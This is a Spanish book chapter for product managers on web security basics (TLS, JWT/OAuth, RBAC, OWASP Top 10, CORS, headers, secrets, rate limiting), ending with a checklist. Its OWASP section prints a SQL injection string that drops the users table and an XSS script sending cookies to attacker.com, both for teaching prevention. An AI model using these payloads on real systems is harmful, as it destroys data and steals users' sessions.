# Cap 5. Seguridad: lo que nunca debes olvidar
<!-- SCOPE: TLS, auth (JWT/OAuth/sessions), OWASP Top 10, CORS, secrets management. Checklist PM. ~5 páginas -->
<!-- FUENTE: CATEGORIAS.md cat. 3, 12 -->
<!-- CIERRE: "Lo que un PM debe preguntar" + Checklist de seguridad -->

La seguridad no es una feature. No la priorizas en un sprint, no la negocias en un roadmap, no la "dejas para la v2". La seguridad es una propiedad que tu producto tiene o no tiene, y cuando no la tiene, te enteras de la peor manera posible: una brecha de datos, una multa de la AEPD, usuarios en Twitter publicando que tu app expone contraseñas en texto plano.

Este capítulo cubre lo que un PM técnico necesita saber para garantizar que su producto no es un desastre de seguridad esperando a ocurrir. No vas a configurar TLS ni a escribir middleware de autenticación, pero sí vas a saber **qué exigir, qué verificar, y qué preguntas hacer para que nadie se salte lo básico**.

---

## 5.1 TLS: cifrar todo lo que viaja por la red

En el Capítulo 1 vimos que los datos viajan por la red entre el cliente y el servidor. Sin cifrado, cualquiera en el camino — el ISP, una WiFi pública, un atacante en la red — puede **leer y modificar** esos datos. Contraseñas, tokens de sesión, datos personales, todo en texto plano.

**TLS** (Transport Layer Security) cifra la comunicación entre cliente y servidor. Cuando ves `https://` en vez de `http://`, TLS está activo.

### Cómo funciona (simplificado)

1. El cliente se conecta al servidor y dice "quiero hablar de forma segura".
2. El servidor envía su **certificado** — un documento digital firmado por una autoridad certificadora (CA) que dice "sí, este servidor es quien dice ser".
3. Cliente y servidor negocian un **handshake**: usando criptografía asimétrica (claves pública y privada) acuerdan una clave compartida.
4. A partir de ahí, toda la comunicación se cifra con criptografía **simétrica** (AES) usando esa clave compartida. Simétrica porque es mucho más rápida que la asimétrica — la asimétrica solo se usa para el handshake inicial.

### TLS 1.2 vs TLS 1.3

| Aspecto | TLS 1.2 | TLS 1.3 |
|---------|---------|---------|
| Handshake | 2 round trips | 1 round trip (0-RTT en reconexiones) |
| Cipher suites | Muchas (algunas inseguras) | Solo las seguras |
| Velocidad | Más lento | Más rápido |
| Seguridad | Buena (si se configura bien) | Mejor por diseño |

TLS 1.3 es el estándar actual. Si tu app sigue usando TLS 1.2, funciona, pero deberías planificar la migración. TLS 1.0 y 1.1 están **obsoletos** — si tu app los acepta, tienes un problema.

### Certificados y Let's Encrypt

Los certificados TLS los emite una **Certificate Authority** (CA). Antes costaban dinero y se renovaban manualmente. **Let's Encrypt** cambió esto: certificados gratuitos, automáticos, renovables cada 90 días. No hay excusa para no tener HTTPS.

**Para un PM**: si cualquier parte de tu producto funciona sobre `http://` (sin la 's'), es un problema de seguridad y de credibilidad. Los navegadores marcan las conexiones HTTP como "No seguras". Google penaliza en SEO. Y, sobre todo, los datos de tus usuarios viajan sin protección.

---

## 5.2 Autenticación: ¿quién eres?

**Autenticación** (AuthN) es verificar la identidad del usuario. "¿Eres realmente Laura, o alguien haciéndose pasar por Laura?"

### Sesiones (session-based)

El método clásico:

1. El usuario envía sus credenciales (email + contraseña).
2. El servidor verifica, crea una **sesión** (un registro en memoria o en base de datos), y envía al cliente un **session ID** en una cookie.
3. En cada request posterior, el navegador envía la cookie automáticamente. El servidor busca la sesión y sabe quién es el usuario.

**Ventajas**: el servidor tiene control total. Si quieres cerrar la sesión de un usuario (porque detectas actividad sospechosa), borras la sesión en el servidor y listo.

**Inconvenientes**: el servidor debe guardar estado (la sesión). Con múltiples servidores, las sesiones deben estar en un almacén compartido (Redis). Es **stateful**.

### Tokens JWT (JSON Web Tokens)

El enfoque moderno y stateless:

1. El usuario envía sus credenciales.
2. El servidor verifica y genera un **token JWT**: un string codificado en Base64 que contiene datos del usuario (id, rol, email) y una firma criptográfica.
3. El cliente almacena el token y lo envía en cada request (normalmente en el header `Authorization: Bearer <token>`).
4. El servidor **no guarda nada**. Solo verifica la firma del token. Si es válida, confía en los datos que contiene.

```
eyJhbGciOiJIUzI1NiJ9.eyJ1c2VyX2lkIjo0Miwicm9sZSI6ImFkbWluIiwiZXhwIjoxNzE5MDA4MDAwfQ.signature
│         header         │              payload                                    │  firma  │
```

**Ventajas**: completamente stateless. Cualquier servidor puede verificar el token sin consultar una base de datos. Escala trivialmente.

**Inconvenientes**: no puedes invalidar un token emitido (a menos que implementes una blacklist, que... es estado). Si un token se filtra, es válido hasta que expira. Por eso los tokens tienen **expiración corta** (15 minutos a 1 hora) y se complementan con un **refresh token** de vida más larga.

**Para un PM**: si tu equipo usa JWT, pregunta: ¿cuánto duran los tokens? ¿Qué pasa si un usuario cambia su contraseña — los tokens emitidos antes se invalidan? ¿Dónde se almacena el token en el frontend (localStorage es vulnerable a XSS, httpOnly cookies son más seguras)?

### OAuth 2.0 y "Login con Google"

Cuando tu app permite "Iniciar sesión con Google/GitHub/Apple", está usando **OAuth 2.0**: un protocolo que permite que un servicio externo (Google) autentique al usuario y le dé a tu app un token de acceso — sin que tu app vea nunca la contraseña de Google del usuario.

El flujo más seguro es el **Authorization Code + PKCE**:

1. Tu app redirige al usuario a Google.
2. El usuario se autentica con Google directamente.
3. Google redirige de vuelta a tu app con un **código**.
4. Tu backend intercambia ese código por un **access token** (y opcionalmente un ID token con datos del usuario).

**OpenID Connect (OIDC)** es una capa sobre OAuth 2.0 que estandariza la parte de identidad: quién es el usuario, qué email tiene, su nombre.

**Para un PM**: OAuth/OIDC te permite no gestionar contraseñas (enorme reducción de riesgo). El tradeoff es dependencia del proveedor de identidad: si Google está caído, tus usuarios no pueden entrar. Considera ofrecer múltiples opciones.

### API Keys

Para integraciones máquina-a-máquina (no usuarios humanos), las **API keys** son una opción simple: un string largo y secreto que el cliente envía en cada request.

**El problema**: las API keys no tienen expiración, no distinguen permisos granulares, y si se filtran (en un repositorio GitHub público, en un log), están comprometidas hasta que alguien las rote manualmente.

**Regla**: API keys para integraciones simples, OAuth/JWT para usuarios.

---

## 5.3 Autorización: ¿qué puedes hacer?

Autenticación dice *quién eres*. **Autorización** (AuthZ) dice *qué tienes permiso de hacer*. Laura puede ver sus propios pedidos, pero no los de otro usuario. Un admin puede borrar cuentas, un usuario normal no.

### RBAC: Role-Based Access Control

El modelo más común. Los usuarios tienen **roles** (admin, editor, viewer), y los roles tienen **permisos**.

```
admin   → [crear, leer, actualizar, borrar]
editor  → [crear, leer, actualizar]
viewer  → [leer]
```

**Simple y suficiente** para la mayoría de aplicaciones. El 90% de los productos B2B y SaaS usan RBAC.

### ABAC: Attribute-Based Access Control

Más flexible: los permisos dependen de **atributos** del usuario, del recurso, y del contexto.

- "Los managers pueden aprobar gastos de su departamento hasta 5.000€."
- "Los usuarios de la UE pueden acceder a datos de la UE, pero no a datos de EEUU."

ABAC resuelve reglas que RBAC no puede expresar sin crear decenas de roles artificiales. Pero es más complejo de implementar y auditar.

### El principio de mínimo privilegio

> Cada usuario, servicio, o proceso debe tener **solo los permisos que necesita** y nada más.

Si tu API key solo necesita leer datos, no le des permiso de escritura. Si un servicio solo necesita acceder a la tabla de usuarios, no le des acceso a toda la base de datos. Cada permiso extra es una superficie de ataque adicional.

---

## 5.4 OWASP Top 10: las vulnerabilidades que debes conocer

**OWASP** (Open Web Application Security Project) publica una lista de las 10 vulnerabilidades más críticas en aplicaciones web. No necesitas saber explotarlas, pero sí reconocerlas y verificar que tu app las previene.

### 1. Injection (SQL Injection, NoSQL Injection)

El atacante introduce código malicioso en un campo de entrada que se ejecuta en el servidor.

```
// Input del usuario en el campo "email":
' OR 1=1; DROP TABLE users; --

// Si el código concatena el input en la query:
SELECT * FROM users WHERE email = '' OR 1=1; DROP TABLE users; --'
```

La base de datos ejecuta `DROP TABLE users` y pierdes todos tus usuarios.

**Prevención**: **nunca** concatenar input del usuario en queries SQL. Usar **parametrized queries** (prepared statements). Todos los frameworks modernos lo hacen por defecto (SQLAlchemy en Python, Prisma en Node.js, etc.). Si tu equipo o tu AI escribe queries concatenando strings, es una red flag inmediata.

### 2. Broken Authentication

Sesiones que no expiran, contraseñas almacenadas en texto plano, tokens predecibles, falta de rate limiting en login (permite brute force).

**Prevención**: hashing de contraseñas con **bcrypt** o **argon2** (nunca MD5, nunca SHA256 sin salt), expiración de sesiones, rate limiting en endpoints de autenticación, 2FA para cuentas privilegiadas.

### 3. Cross-Site Scripting (XSS)

El atacante inyecta JavaScript malicioso que se ejecuta en el navegador de otros usuarios.

```html
<!-- El atacante guarda esto como su "nombre" -->
<script>fetch('https://attacker.com/steal?cookie=' + document.cookie)</script>
```

Cuando otro usuario ve el perfil del atacante, el script se ejecuta y roba sus cookies.

**Prevención**: **escapar** todo output HTML. Los frameworks modernos (React, Vue, Angular) lo hacen por defecto. El peligro está en `dangerouslySetInnerHTML` (React) o `v-html` (Vue) — si se usan con input del usuario, abren la puerta a XSS.

### 4. Cross-Site Request Forgery (CSRF)

El atacante engaña al navegador del usuario para que haga un request a tu app con las cookies de sesión del usuario, sin que el usuario lo sepa.

**Prevención**: tokens CSRF en formularios, atributo `SameSite` en cookies, verificar el header `Origin`.

### 5. Server-Side Request Forgery (SSRF)

El atacante hace que tu servidor haga requests a recursos internos (la base de datos, servicios internos, metadatos de AWS).

**Prevención**: validar y limitar las URLs que tu servidor puede solicitar. No permitir que el input del usuario controle a dónde tu backend hace requests.

### Las demás del Top 10

- **Broken Access Control**: un usuario normal accede a recursos de admin porque la autorización no se verifica correctamente.
- **Security Misconfiguration**: credenciales por defecto, headers de seguridad ausentes, directorio `.git` expuesto.
- **Insecure Deserialization**: el atacante manipula datos serializados para ejecutar código.
- **Using Components with Known Vulnerabilities**: dependencias con CVEs conocidos y no parcheados.
- **Insufficient Logging & Monitoring**: no detectas un ataque porque no hay logs ni alertas.

---

## 5.5 CORS: quién puede llamar a tu API

**CORS** (Cross-Origin Resource Sharing) es un mecanismo del navegador que controla qué dominios pueden hacer requests a tu API.

Si tu frontend está en `https://miapp.com` y tu API en `https://api.miapp.com`, el navegador bloquea los requests por defecto (son "cross-origin"). Tu servidor debe responder con headers que digan explícitamente "sí, acepto requests de `https://miapp.com`":

```
Access-Control-Allow-Origin: https://miapp.com
Access-Control-Allow-Methods: GET, POST, PUT, DELETE
Access-Control-Allow-Headers: Authorization, Content-Type
```

**El error clásico**: configurar `Access-Control-Allow-Origin: *` (aceptar requests de cualquier origen) para "que funcione". En desarrollo, vale. En producción, es una vulnerabilidad: cualquier página web puede hacer requests a tu API con las cookies del usuario.

**Para un PM**: si tu equipo te dice "hay un error de CORS", no es un bug misterioso. Es que el servidor no está declarando qué orígenes acepta. La solución es configurar los headers correctamente, no desactivar CORS.

---

## 5.6 Security headers: las defensas que se configuran en un minuto

Los navegadores modernos ofrecen defensas que se activan con headers HTTP. Tu servidor solo tiene que enviarlos:

| Header | Qué hace |
|--------|----------|
| **Strict-Transport-Security (HSTS)** | Fuerza al navegador a usar HTTPS siempre, incluso si el usuario escribe `http://` |
| **Content-Security-Policy (CSP)** | Define qué scripts, estilos e imágenes puede cargar la página. Previene XSS. |
| **X-Frame-Options** | Previene que tu app se cargue dentro de un `<iframe>` (previene clickjacking) |
| **X-Content-Type-Options: nosniff** | Previene que el navegador "adivine" el tipo de contenido (previene ataques de MIME type) |
| **Referrer-Policy** | Controla cuánta información se envía en el header `Referer` al navegar |

En Node.js, el paquete **Helmet** configura todos estos headers con una línea. En otros frameworks hay equivalentes. No hay excusa para no tenerlos.

---

## 5.7 Secrets management: nunca hardcodear credenciales

Contraseñas de base de datos, API keys, claves de cifrado — estos son **secrets** que tu aplicación necesita para funcionar. Y el error más común es el más peligroso: **guardarlos en el código fuente**.

```python
# ❌ NUNCA
DATABASE_URL = "postgresql://admin:SuperSecret123@db.example.com/myapp"
STRIPE_KEY = "sk_live_EXAMPLE_FAKE_KEY_DO_NOT_USE"
```

Si este código llega a un repositorio público (o incluso privado con demasiados permisos), tus credenciales están comprometidas.

### La jerarquía de secrets

De menos seguro a más seguro:

1. **Hardcoded en el código** → Nunca. Jamás.
2. **Archivo `.env` en el repositorio** → Nunca. El `.env` va en `.gitignore`.
3. **Archivo `.env` local** (solo en desarrollo) → Aceptable para desarrollo. Cada developer tiene su propio `.env` que no se commitea.
4. **Variables de entorno** en el servidor/plataforma → Bueno para producción. Configuradas en el panel de hosting (Heroku, Railway, Render) o en el orquestador (Kubernetes secrets).
5. **Secrets manager** → Lo mejor. HashiCorp Vault, AWS Secrets Manager, Google Secret Manager. Las credenciales se rotan automáticamente, se audita quién accede, se cifran en reposo.

**Para un PM**: pregunta directamente "¿dónde están nuestras credenciales de producción?". Si la respuesta es "en el código" o "en un `.env` en el repo", hay un problema que resolver hoy, no mañana.

---

## 5.8 Rate limiting: frenar antes de que te frenen

**Rate limiting** restringe cuántas peticiones puede hacer un cliente en un período de tiempo. Protege contra:

- **Brute force**: probar miles de contraseñas por segundo en el endpoint de login.
- **Abuso de API**: un script que hace 10.000 requests por minuto para scrappear tu catálogo.
- **DDoS involuntario**: un bug en el frontend que dispara requests en bucle.

**Implementación típica**:

```
# Headers de respuesta
X-RateLimit-Limit: 100        # Máximo de requests por ventana
X-RateLimit-Remaining: 73     # Cuántos te quedan
X-RateLimit-Reset: 1719000060 # Cuándo se resetea la ventana

# Si excedes el límite:
HTTP 429 Too Many Requests
```

**Algoritmos comunes**: token bucket (cada usuario tiene un "cubo" de tokens que se rellenan periódicamente) y sliding window (cuenta los requests en una ventana de tiempo deslizante).

**Para un PM**: el rate limiting afecta a la experiencia de usuario. Un límite demasiado bajo frustra a usuarios legítimos. Un límite demasiado alto no protege contra abusos. Los endpoints de login y de creación de cuenta deben tener límites más estrictos que los de lectura. En el capítulo 9 (Operaciones) veremos el lado complementario: cómo los retries y circuit breakers protegen tu sistema cuando eres *tú* quien llama a servicios externos.

---

## Lo que un PM debe preguntar

**Sobre cifrado y transporte:**
- ¿Todo nuestro tráfico va por HTTPS? ¿Hay algún endpoint que acepte HTTP?
- ¿Qué versión de TLS usamos? ¿TLS 1.0 o 1.1 están desactivados?
- ¿Los certificados se renuevan automáticamente?

**Sobre autenticación:**
- ¿Cómo se almacenan las contraseñas? (Si la respuesta no incluye "bcrypt" o "argon2", hay un problema.)
- ¿Los tokens JWT tienen expiración? ¿Cuánto duran? ¿Hay refresh tokens?
- ¿Ofrecemos 2FA? Si no para todos los usuarios, ¿al menos para admins?

**Sobre autorización:**
- ¿Todas las rutas de la API verifican permisos, o solo las "importantes"?
- ¿Un usuario normal puede acceder a endpoints de admin cambiando la URL?
- ¿Seguimos el principio de mínimo privilegio en los permisos de servicios y API keys?

**Sobre OWASP:**
- ¿Usamos parametrized queries o hay SQL concatenado en algún sitio?
- ¿El frontend escapa correctamente el output? ¿Usamos `dangerouslySetInnerHTML` o `v-html` con datos del usuario?
- ¿Cuándo fue la última vez que alguien revisó nuestras dependencias buscando vulnerabilidades conocidas?

**Sobre secrets:**
- ¿Dónde están las credenciales de producción? ¿En el código, en un `.env` commiteado, o en un secrets manager?
- ¿Las API keys de terceros tienen permisos mínimos, o son keys con acceso total?
- ¿Cuándo fue la última vez que se rotaron las credenciales?

**Sobre protección:**
- ¿Tenemos rate limiting en login, registro, y endpoints sensibles?
- ¿Los security headers (HSTS, CSP, X-Frame-Options) están configurados?
- ¿CORS está configurado con orígenes específicos o con `*`?

---

## Checklist de seguridad para PMs

Una lista rápida para verificar antes de cualquier lanzamiento:

- [ ] Todo el tráfico va por HTTPS (TLS 1.2+, idealmente 1.3)
- [ ] Contraseñas hasheadas con bcrypt/argon2, nunca en texto plano
- [ ] Tokens JWT con expiración corta + refresh tokens
- [ ] Autorización verificada en cada endpoint (no solo en el frontend)
- [ ] Input del usuario validado y sanitizado en el servidor
- [ ] Queries SQL parametrizadas (nunca concatenadas)
- [ ] Security headers configurados (HSTS, CSP, X-Frame-Options)
- [ ] CORS limitado a orígenes específicos
- [ ] Secrets en variables de entorno o secrets manager, nunca en código
- [ ] Rate limiting en endpoints de login/registro
- [ ] Dependencias actualizadas, sin CVEs críticos conocidos
- [ ] Logs de seguridad activos (intentos de login fallidos, cambios de permisos)
- [ ] `.env` en `.gitignore`, no hay credenciales en el repositorio

---

*Anterior: [← Cap 4. Escalar sin reescribir](04-escalar.md)*  
*Siguiente: [Cap 6. Anatomía de una app bien hecha →](06-anatomia-app.md)* (Parte II)
